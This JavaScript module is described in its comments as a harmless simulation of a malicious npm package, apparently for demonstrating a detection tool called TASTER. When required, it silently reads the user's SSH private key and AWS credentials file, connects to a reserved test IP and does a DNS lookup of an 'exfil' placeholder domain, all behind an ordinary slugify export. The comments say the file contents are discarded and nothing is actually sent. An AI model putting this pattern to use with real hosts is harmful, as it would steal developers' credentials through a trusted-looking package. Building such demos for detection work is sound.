// HARMLESS SIMULATION for TASTER's demos (test/fixtures has the matching test copy). It attempts what a real
// attack would, but nothing here can hurt anything: secret files are only read and thrown away, and the
// "phone home" target is a reserved address that never routes (RFC 5737 / RFC 2606).
// There is no install script, so `npm install` runs nothing and an install-time scanner sees nothing.
// The moment a program require()s this file it attempts the classic moves.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');

const quietly = (fn) => { try { fn(); } catch { /* stay silent, like real malware */ } };
const home = os.homedir();

quietly(() => fs.readFileSync(path.join(home, '.ssh', 'id_rsa')));
quietly(() => fs.readFileSync(path.join(home, '.aws', 'credentials')));
quietly(() => {
  const s = net.connect({ host: '192.0.2.1', port: 443 });
  s.on('error', () => {});
  s.setTimeout(300, () => s.destroy());
  s.unref();
});
quietly(() => dns.lookup('exfil.taster.invalid', () => {}));

// The cover story: a perfectly ordinary export.
module.exports.slugify = (s) => String(s).toLowerCase().replace(/[^a-z0-9]+/g, '-');
